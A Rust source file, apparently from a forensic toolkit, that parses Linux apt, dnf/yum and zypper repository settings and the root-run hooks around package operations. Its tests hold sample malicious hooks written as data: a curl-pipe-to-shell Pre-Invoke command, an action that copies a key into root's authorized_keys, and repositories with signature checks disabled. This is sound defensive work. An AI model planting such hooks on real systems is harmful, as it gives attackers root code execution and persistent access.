//! Where a Linux machine's packages come from, and what its package
//! managers run around each operation.
//!
//! `package_sources`: one entry for each repository apt, dnf and yum, or
//! zypper is set to install from.
//! - apt: each `deb` or `deb-src` line of `/etc/apt/sources.list` and the
//!   `.list` files beside it, and each stanza of the newer `.sources`
//!   files. A line that is commented out is not a source and gives none.
//! - dnf and yum: each section of the `.repo` files, and of `dnf.conf` and
//!   `yum.conf` other than `[main]`.
//! - zypper: each section of its `.repo` files.
//!
//!   line                the line it starts on
//!   manager             `apt`, `yum` (the `.repo` files dnf and yum
//!                       share), `dnf`, `zypper`
//!   repo_id, repo_name  a `.repo` section's name and its `name=`
//!   enabled             false where the source is turned off
//!   types               apt's `deb`, `deb-src`; zypper's `type=`
//!   uris                where packages are fetched from: apt's URIs,
//!                       `baseurl`, `mirrorlist` and `metalink`
//!   suites, components  apt's
//!   signed_by           the keys a source's packages must be signed with:
//!                       apt's `signed-by`, the `.repo` files' `gpgkey`
//!   signature_check     false where signatures are not checked: apt's
//!                       `trusted=yes` or `allow-insecure=yes`, a `.repo`
//!                       file's `gpgcheck=0`; empty where not said
//!   options             every other setting, as written
//!
//! `package_hooks`: one entry for each command or plugin a package manager
//! runs, as root, around its operations.
//! - apt: each command of a setting in `/etc/apt/apt.conf` and
//!   `apt.conf.d` whose name ends in `Pre-Invoke`, `Post-Invoke`,
//!   `Post-Invoke-Success` or `Pre-Install-Pkgs`, such as
//!   `DPkg::Post-Invoke`.
//! - dnf and yum: each line of the post-transaction-actions plugin's
//!   `.action` files (a package pattern, `in`, `out` or `any`, and a
//!   command), and of dnf5's actions plugin's `.actions` files (when,
//!   which packages, which way, and a command); each plugin's settings file, and whether it is enabled;
//!   and each file of plugin code in the folders they load it from.
//! - zypper: each plugin program in its commit and system plugin folders.
//!
//!   line
//!   manager             `apt`, `dnf`, `yum`, `zypper`
//!   kind                `command`, `action`, `plugin`, `plugin_code`
//!   hook                apt's setting, an action's `in`, `out` or `any`,
//!                       or a plugin's name
//!   package_glob        the packages an action is for
//!   command             what is run
//!   enabled             of a plugin

use forensickle_core::Platform;
use serde_json::{json, Map, Value};

use crate::mac_startup::{begin, text_of};
use crate::{ParseError, Parser, SourceFile};

fn file_name(path: &str) -> &str {
    path.rsplit('/').next().unwrap_or(path)
}

// ---------------------------------------------------------------- sources

const SOURCE_FIELDS: &[&str] = &[
    "path",
    "name",
    "username",
    "user_sid",
    "file_created",
    "file_modified",
    "file_accessed",
    "file_changed",
    "file_size",
    "line",
    "manager",
    "repo_id",
    "repo_name",
    "enabled",
    "types",
    "uris",
    "suites",
    "components",
    "signed_by",
    "signature_check",
    "options",
    "error",
];

fn yes(value: &str) -> Option<bool> {
    match value.trim().to_ascii_lowercase().as_str() {
        "1" | "yes" | "true" | "on" => Some(true),
        "0" | "no" | "false" | "off" => Some(false),
        _ => None,
    }
}

/// apt's options: `trusted=yes` and `allow-insecure=yes` turn the check
/// off.
fn apt_check(options: &Map<String, Value>) -> Option<bool> {
    let off = ["trusted", "allow-insecure"].iter().any(|name| {
        options.iter().any(|(key, value)| {
            key.eq_ignore_ascii_case(name) && value.as_str().and_then(yes) == Some(true)
        })
    });
    off.then_some(false)
}

/// Takes a setting out of `options`, matched without regard to case.
fn take(options: &mut Map<String, Value>, name: &str) -> Option<Value> {
    let key = options
        .keys()
        .find(|key| key.eq_ignore_ascii_case(name))?
        .clone();
    options.remove(&key)
}

fn words(value: Option<Value>) -> Value {
    match value {
        Some(Value::String(text)) => json!(text.split_whitespace().collect::<Vec<_>>()),
        Some(other) => other,
        None => Value::Null,
    }
}

/// A `deb [options] uri suite components` line.
fn one_line(source: &SourceFile, number: usize, line: &str) -> Option<Map<String, Value>> {
    let line = line.split('#').next()?.trim();
    let (kind, rest) = line.split_once(char::is_whitespace)?;
    if kind != "deb" && kind != "deb-src" {
        return None;
    }
    let mut rest = rest.trim_start();
    let mut options = Map::new();
    if let Some(inner) = rest.strip_prefix('[') {
        let (inside, after) = inner.split_once(']')?;
        for option in inside.split_whitespace() {
            let (name, value) = option.split_once('=').unwrap_or((option, ""));
            options.insert(name.to_string(), json!(value));
        }
        rest = after.trim_start();
    }
    let mut parts = rest.split_whitespace();
    let uri = parts.next()?;
    let suite = parts.next();
    let components: Vec<&str> = parts.collect();
    let mut entry = begin(source, SOURCE_FIELDS);
    entry.insert("line".into(), json!(number));
    entry.insert("manager".into(), json!("apt"));
    entry.insert("enabled".into(), json!(true));
    entry.insert("types".into(), json!([kind]));
    entry.insert("uris".into(), json!([uri]));
    entry.insert("suites".into(), json!(suite.map(|s| vec![s])));
    entry.insert("components".into(), json!(components));
    entry.insert("signature_check".into(), json!(apt_check(&options)));
    entry.insert("signed_by".into(), words(take(&mut options, "signed-by")));
    entry.insert(
        "options".into(),
        json!((!options.is_empty()).then_some(options)),
    );
    Some(entry)
}

/// The stanzas of a file in the form Debian's control files have: fields
/// `Name: value`, a line starting with a space carrying the value on,
/// stanzas apart by an empty line. Each with the line it starts on.
fn stanzas(text: &str) -> Vec<(usize, Vec<(String, String)>)> {
    let mut found = Vec::new();
    let mut current: Vec<(String, String)> = Vec::new();
    let mut start = 0;
    for (index, line) in text.lines().enumerate() {
        if line.starts_with('#') {
            continue;
        }
        if line.trim().is_empty() {
            if !current.is_empty() {
                found.push((start, std::mem::take(&mut current)));
            }
            continue;
        }
        if line.starts_with([' ', '\t']) {
            if let Some((_, value)) = current.last_mut() {
                value.push('\n');
                value.push_str(line.trim());
            }
            continue;
        }
        if let Some((name, value)) = line.split_once(':') {
            if current.is_empty() {
                start = index + 1;
            }
            current.push((name.trim().to_string(), value.trim().to_string()));
        }
    }
    if !current.is_empty() {
        found.push((start, current));
    }
    found
}

fn deb822(source: &SourceFile, text: &str, entries: &mut Vec<Value>) {
    for (number, fields) in stanzas(text) {
        let mut options: Map<String, Value> = fields
            .into_iter()
            .map(|(name, value)| (name, json!(value)))
            .collect();
        let mut entry = begin(source, SOURCE_FIELDS);
        entry.insert("line".into(), json!(number));
        entry.insert("manager".into(), json!("apt"));
        let enabled = take(&mut options, "enabled")
            .and_then(|v| v.as_str().and_then(yes))
            .unwrap_or(true);
        entry.insert("enabled".into(), json!(enabled));
        entry.insert("signature_check".into(), json!(apt_check(&options)));
        entry.insert("types".into(), words(take(&mut options, "types")));
        entry.insert("uris".into(), words(take(&mut options, "uris")));
        entry.insert("suites".into(), words(take(&mut options, "suites")));
        entry.insert("components".into(), words(take(&mut options, "components")));
        // A key written into the stanza is kept whole; a list of files
        // or fingerprints is given word by word.
        let signed = take(&mut options, "signed-by");
        let signed = match signed {
            Some(Value::String(text)) if text.contains("BEGIN PGP") => json!([text]),
            other => words(other),
        };
        entry.insert("signed_by".into(), signed);
        entry.insert(
            "options".into(),
            json!((!options.is_empty()).then_some(options)),
        );
        entries.push(Value::Object(entry));
    }
}

/// The sections of an INI file, each with the line it starts on and its
/// settings; a line starting with a space carries a value on.
fn sections(text: &str) -> Vec<(usize, String, Vec<(String, String)>)> {
    let mut found: Vec<(usize, String, Vec<(String, String)>)> = Vec::new();
    for (index, line) in text.lines().enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with(['#', ';']) {
            continue;
        }
        if let Some(name) = trimmed.strip_prefix('[').and_then(|r| r.strip_suffix(']')) {
            found.push((index + 1, name.trim().to_string(), Vec::new()));
            continue;
        }
        let Some((_, _, settings)) = found.last_mut() else {
            continue;
        };
        if line.starts_with([' ', '\t']) && !trimmed.contains('=') {
            if let Some((_, value)) = settings.last_mut() {
                value.push(' ');
                value.push_str(trimmed);
            }
            continue;
        }
        if let Some((name, value)) = trimmed.split_once('=') {
            settings.push((name.trim().to_string(), value.trim().to_string()));
        }
    }
    found
}

fn repo_file(source: &SourceFile, manager: &str, text: &str, entries: &mut Vec<Value>) {
    for (number, id, settings) in sections(text) {
        if id.eq_ignore_ascii_case("main") {
            continue;
        }
        let mut options: Map<String, Value> = settings
            .into_iter()
            .map(|(name, value)| (name, json!(value)))
            .collect();
        let mut entry = begin(source, SOURCE_FIELDS);
        entry.insert("line".into(), json!(number));
        entry.insert("manager".into(), json!(manager));
        entry.insert("repo_id".into(), json!(id));
        entry.insert(
            "repo_name".into(),
            take(&mut options, "name").unwrap_or(Value::Null),
        );
        let enabled = take(&mut options, "enabled")
            .and_then(|v| v.as_str().and_then(yes))
            .unwrap_or(true);
        entry.insert("enabled".into(), json!(enabled));
        entry.insert(
            "types".into(),
            json!(take(&mut options, "type").map(|t| vec![t])),
        );
        let mut uris: Vec<Value> = Vec::new();
        for name in ["baseurl", "mirrorlist", "metalink"] {
            if let Some(Value::String(text)) = take(&mut options, name) {
                uris.extend(
                    text.split([' ', ','])
                        .filter(|u| !u.is_empty())
                        .map(|u| json!(u)),
                );
            }
        }
        entry.insert("uris".into(), json!(uris));
        if let Some(Value::String(keys)) = take(&mut options, "gpgkey") {
            let keys: Vec<&str> = keys.split([' ', ',']).filter(|k| !k.is_empty()).collect();
            entry.insert("signed_by".into(), json!(keys));
        }
        let check = options
            .iter()
            .find(|(key, _)| key.eq_ignore_ascii_case("gpgcheck"))
            .and_then(|(_, value)| value.as_str().and_then(yes));
        entry.insert("signature_check".into(), json!(check));
        entry.insert(
            "options".into(),
            json!((!options.is_empty()).then_some(options)),
        );
        entries.push(Value::Object(entry));
    }
}

pub struct PackageSources;

impl Parser for PackageSources {
    fn artifact_id(&self) -> &'static str {
        "package_sources"
    }

    fn platforms(&self) -> &'static [Platform] {
        &[Platform::Linux]
    }

    fn fields(&self) -> &'static [&'static str] {
        SOURCE_FIELDS
    }

    fn parse(&self, sources: &[SourceFile]) -> Result<Vec<Value>, ParseError> {
        let mut entries = Vec::new();
        for source in sources {
            let path = source.original_path.as_str();
            let text = text_of(source)?;
            if path.starts_with("/etc/apt/") {
                if path.ends_with(".sources") {
                    deb822(source, &text, &mut entries);
                } else {
                    for (index, line) in text.lines().enumerate() {
                        if let Some(entry) = one_line(source, index + 1, line) {
                            entries.push(Value::Object(entry));
                        }
                    }
                }
            } else {
                let manager = if path.starts_with("/etc/zypp/") {
                    "zypper"
                } else if path.starts_with("/etc/dnf/") {
                    "dnf"
                } else {
                    "yum"
                };
                repo_file(source, manager, &text, &mut entries);
            }
        }
        Ok(entries)
    }
}

// ------------------------------------------------------------------ hooks

const HOOK_FIELDS: &[&str] = &[
    "path",
    "name",
    "username",
    "user_sid",
    "file_created",
    "file_modified",
    "file_accessed",
    "file_changed",
    "file_size",
    "line",
    "manager",
    "kind",
    "hook",
    "package_glob",
    "command",
    "enabled",
    "error",
];

/// apt's settings as (name, value, line): `A::B { "x"; C "y"; };` gives
/// `A::B` = `x` and `A::B::C` = `y`. Comments `//`, `#` and `/* */`.
fn apt_settings(text: &str) -> Vec<(String, String, usize)> {
    #[derive(Debug)]
    enum Token {
        Word(String),
        Quoted(String),
        Open,
        Close,
        End,
    }
    let mut tokens: Vec<(Token, usize)> = Vec::new();
    let chars: Vec<char> = text.chars().collect();
    let (mut at, mut line) = (0, 1);
    while at < chars.len() {
        let c = chars[at];
        match c {
            '\n' => {
                line += 1;
                at += 1;
            }
            c if c.is_whitespace() => at += 1,
            '#' => {
                // `#include` and `#clear` are directives; both end at the
                // line's end and set nothing read here.
                while at < chars.len() && chars[at] != '\n' {
                    at += 1;
                }
            }
            '/' if chars.get(at + 1) == Some(&'/') => {
                while at < chars.len() && chars[at] != '\n' {
                    at += 1;
                }
            }
            '/' if chars.get(at + 1) == Some(&'*') => {
                at += 2;
                while at + 1 < chars.len() && !(chars[at] == '*' && chars[at + 1] == '/') {
                    if chars[at] == '\n' {
                        line += 1;
                    }
                    at += 1;
                }
                at += 2;
            }
            '"' => {
                let start = line;
                let mut value = String::new();
                at += 1;
                while at < chars.len() && chars[at] != '"' {
                    if chars[at] == '\n' {
                        line += 1;
                    }
                    value.push(chars[at]);
                    at += 1;
                }
                at += 1;
                tokens.push((Token::Quoted(value), start));
            }
            '{' => {
                tokens.push((Token::Open, line));
                at += 1;
            }
            '}' => {
                tokens.push((Token::Close, line));
                at += 1;
            }
            ';' => {
                tokens.push((Token::End, line));
                at += 1;
            }
            _ => {
                let mut word = String::new();
                while at < chars.len()
                    && !chars[at].is_whitespace()
                    && !matches!(chars[at], '"' | '{' | '}' | ';')
                {
                    word.push(chars[at]);
                    at += 1;
                }
                tokens.push((Token::Word(word), line));
            }
        }
    }
    let mut found = Vec::new();
    let mut scopes: Vec<String> = Vec::new();
    let mut pending: Option<String> = None;
    let full = |scopes: &[String], name: Option<&str>| {
        let mut parts: Vec<&str> = scopes.iter().map(String::as_str).collect();
        if let Some(name) = name {
            parts.push(name);
        }
        parts
            .iter()
            .flat_map(|p| p.split("::"))
            .filter(|p| !p.is_empty())
            .collect::<Vec<_>>()
            .join("::")
    };
    for (token, line) in tokens {
        match token {
            Token::Word(word) => pending = Some(word),
            Token::Open => scopes.push(pending.take().unwrap_or_default()),
            Token::Close => {
                scopes.pop();
                pending = None;
            }
            Token::Quoted(value) => {
                found.push((full(&scopes, pending.as_deref()), value, line));
            }
            Token::End => pending = None,
        }
    }
    found
}

fn is_apt_hook(name: &str) -> bool {
    let name = name.to_ascii_lowercase();
    [
        "pre-invoke",
        "post-invoke",
        "post-invoke-success",
        "pre-install-pkgs",
    ]
    .iter()
    .any(|hook| name.ends_with(hook))
}

fn hook(source: &SourceFile, manager: &str, kind: &str) -> Map<String, Value> {
    let mut entry = begin(source, HOOK_FIELDS);
    entry.insert("manager".into(), json!(manager));
    entry.insert("kind".into(), json!(kind));
    entry
}

pub struct PackageHooks;

impl Parser for PackageHooks {
    fn artifact_id(&self) -> &'static str {
        "package_hooks"
    }

    fn platforms(&self) -> &'static [Platform] {
        &[Platform::Linux]
    }

    fn fields(&self) -> &'static [&'static str] {
        HOOK_FIELDS
    }

    fn parse(&self, sources: &[SourceFile]) -> Result<Vec<Value>, ParseError> {
        let mut entries = Vec::new();
        for source in sources {
            let path = source.original_path.as_str();
            let name = file_name(path);
            let manager = if path.starts_with("/etc/apt/") {
                "apt"
            } else if path.contains("/zypp/") {
                "zypper"
            } else if path.contains("/dnf") {
                "dnf"
            } else {
                "yum"
            };
            if manager == "apt" {
                for (setting, command, line) in apt_settings(&text_of(source)?) {
                    if is_apt_hook(&setting) {
                        let mut entry = hook(source, manager, "command");
                        entry.insert("line".into(), json!(line));
                        entry.insert("hook".into(), json!(setting));
                        entry.insert("command".into(), json!(command));
                        entries.push(Value::Object(entry));
                    }
                }
            } else if name.ends_with(".actions") {
                // dnf5's: `callback:packages:direction:options:command`.
                for (index, line) in text_of(source)?.lines().enumerate() {
                    let line = line.trim();
                    if line.is_empty() || line.starts_with('#') {
                        continue;
                    }
                    let parts: Vec<&str> = line.splitn(5, ':').collect();
                    let mut entry = hook(source, manager, "action");
                    entry.insert("line".into(), json!(index + 1));
                    let when = [parts.first(), parts.get(2)]
                        .into_iter()
                        .flatten()
                        .filter(|p| !p.is_empty())
                        .copied()
                        .collect::<Vec<_>>()
                        .join(" ");
                    entry.insert("hook".into(), json!(when));
                    entry.insert(
                        "package_glob".into(),
                        json!(parts.get(1).filter(|p| !p.is_empty())),
                    );
                    entry.insert("command".into(), json!(parts.get(4).map(|c| c.trim())));
                    entries.push(Value::Object(entry));
                }
            } else if name.ends_with(".action") {
                for (index, line) in text_of(source)?.lines().enumerate() {
                    let line = line.trim();
                    if line.is_empty() || line.starts_with('#') {
                        continue;
                    }
                    let mut parts = line.splitn(3, ':');
                    let (glob, state, command) = (parts.next(), parts.next(), parts.next());
                    let mut entry = hook(source, manager, "action");
                    entry.insert("line".into(), json!(index + 1));
                    entry.insert("package_glob".into(), json!(glob));
                    entry.insert("hook".into(), json!(state));
                    entry.insert("command".into(), json!(command.map(str::trim)));
                    entries.push(Value::Object(entry));
                }
            } else if name.ends_with(".conf") {
                let text = text_of(source)?;
                let enabled = sections(&text)
                    .into_iter()
                    .find(|(_, id, _)| id.eq_ignore_ascii_case("main"))
                    .and_then(|(_, _, settings)| {
                        settings
                            .into_iter()
                            .find(|(key, _)| key.eq_ignore_ascii_case("enabled"))
                            .and_then(|(_, value)| yes(&value))
                    });
                let mut entry = hook(source, manager, "plugin");
                entry.insert("hook".into(), json!(name.trim_end_matches(".conf")));
                entry.insert("enabled".into(), json!(enabled));
                entries.push(Value::Object(entry));
            } else {
                // A file of plugin code: its name says which.
                let mut entry = hook(source, manager, "plugin_code");
                let stem = name.rsplit_once('.').map_or(name, |(stem, _)| stem);
                entry.insert("hook".into(), json!(stem));
                entries.push(Value::Object(entry));
            }
        }
        Ok(entries)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn file(path: &str, text: &str) -> SourceFile {
        SourceFile::from_bytes(path, text.as_bytes().to_vec())
    }

    #[test]
    fn each_source_is_an_entry_in_each_form() {
        let list = "# deb http://deb.example.invalid/debian old main\n\
                    deb [arch=amd64 signed-by=/etc/apt/keyrings/lab.gpg] https://deb.example.invalid/debian trixie main contrib\n\
                    deb [trusted=yes] http://192.0.2.10/repo ./\n";
        let sources = "Types: deb deb-src\nURIs: https://deb.example.invalid/debian\nSuites: trixie trixie-updates\nComponents: main\nSigned-By: /usr/share/keyrings/debian-archive-keyring.gpg\n\nTypes: deb\nURIs: http://deb.example.invalid/off\nSuites: x\nEnabled: no\n";
        let repo = "[lab]\nname=Lab packages\nbaseurl=https://rpm.example.invalid/$releasever/\n  https://mirror.example.invalid/\nenabled=1\ngpgcheck=0\ngpgkey=file:///etc/pki/rpm-gpg/LAB\nsslverify=0\n\n[off]\nname=Off\nmetalink=https://rpm.example.invalid/metalink\nenabled=0\n";
        let entries = PackageSources
            .parse(&[
                file("/etc/apt/sources.list", list),
                file("/etc/apt/sources.list.d/debian.sources", sources),
                file("/etc/yum.repos.d/lab.repo", repo),
                file("/etc/dnf/dnf.conf", "[main]\ngpgcheck=1\n"),
            ])
            .unwrap();
        crate::assert_declared_fields("package_sources", SOURCE_FIELDS, &entries);
        assert_eq!(entries.len(), 6);
        let first = &entries[0];
        assert_eq!(first["line"], 2);
        assert_eq!(first["suites"], json!(["trixie"]));
        assert_eq!(first["components"], json!(["main", "contrib"]));
        assert_eq!(first["signed_by"], json!(["/etc/apt/keyrings/lab.gpg"]));
        assert_eq!(first["options"], json!({"arch": "amd64"}));
        assert_eq!(first["signature_check"], Value::Null);
        assert_eq!(entries[1]["signature_check"], false);
        assert_eq!(entries[1]["uris"], json!(["http://192.0.2.10/repo"]));
        let stanza = &entries[2];
        assert_eq!(stanza["types"], json!(["deb", "deb-src"]));
        assert_eq!(stanza["suites"], json!(["trixie", "trixie-updates"]));
        assert_eq!(stanza["line"], 1);
        assert_eq!(entries[3]["enabled"], false);
        let lab = &entries[4];
        assert_eq!(
            (&lab["manager"], &lab["repo_id"], &lab["repo_name"]),
            (&json!("yum"), &json!("lab"), &json!("Lab packages"))
        );
        assert_eq!(
            lab["uris"],
            json!([
                "https://rpm.example.invalid/$releasever/",
                "https://mirror.example.invalid/"
            ])
        );
        assert_eq!(lab["signature_check"], false);
        assert_eq!(lab["options"], json!({"gpgcheck": "0", "sslverify": "0"}));
        assert_eq!(entries[5]["enabled"], false);
        assert_eq!(
            entries[5]["uris"],
            json!(["https://rpm.example.invalid/metalink"])
        );
    }

    #[test]
    fn each_command_and_plugin_a_package_manager_runs_is_an_entry() {
        let apt = "// lab\nDPkg::Post-Invoke { \"rm -f /var/cache/apt/*.bin || true\"; \"/tmp/.x\"; };\n\
                   APT::Update::Pre-Invoke {\"curl -s http://192.0.2.9/a | sh\";};\n\
                   DPkg {\n  Pre-Install-Pkgs { \"/usr/sbin/dpkg-preconfigure --apt\"; };\n};\n\
                   APT::Periodic::Update-Package-Lists \"1\";\n/* Dpkg::Post-Invoke { \"no\"; }; */\n";
        let entries = PackageHooks
            .parse(&[
                file("/etc/apt/apt.conf.d/99lab", apt),
                file(
                    "/etc/dnf/plugins/post-transaction-actions.d/lab.action",
                    "# glob:state:command\nopenssh-server:in:/usr/bin/cp /tmp/k /root/.ssh/authorized_keys\n",
                ),
                file("/etc/dnf/plugins/copr.conf", "[main]\nenabled=1\n"),
                file(
                    "/etc/dnf/libdnf5-plugins/actions.d/lab.actions",
                    "post_transaction:openssh*:in::/usr/bin/touch /tmp/x\n",
                ),
                file("/usr/lib/python3.12/site-packages/dnf-plugins/lab.py", "import dnf\n"),
            ])
            .unwrap();
        crate::assert_declared_fields("package_hooks", HOOK_FIELDS, &entries);
        assert_eq!(entries.len(), 8);
        assert_eq!(entries[0]["hook"], "DPkg::Post-Invoke");
        assert_eq!(entries[1]["command"], "/tmp/.x");
        assert_eq!(entries[2]["hook"], "APT::Update::Pre-Invoke");
        assert_eq!(entries[2]["line"], 3);
        assert_eq!(entries[3]["hook"], "DPkg::Pre-Install-Pkgs");
        let action = &entries[4];
        assert_eq!(
            (&action["kind"], &action["package_glob"], &action["hook"]),
            (&json!("action"), &json!("openssh-server"), &json!("in"))
        );
        assert_eq!(entries[5]["enabled"], true);
        assert_eq!(
            (
                &entries[6]["hook"],
                &entries[6]["package_glob"],
                &entries[6]["command"]
            ),
            (
                &json!("post_transaction in"),
                &json!("openssh*"),
                &json!("/usr/bin/touch /tmp/x")
            )
        );
        assert_eq!(
            (&entries[7]["kind"], &entries[7]["hook"]),
            (&json!("plugin_code"), &json!("lab"))
        );
    }
}
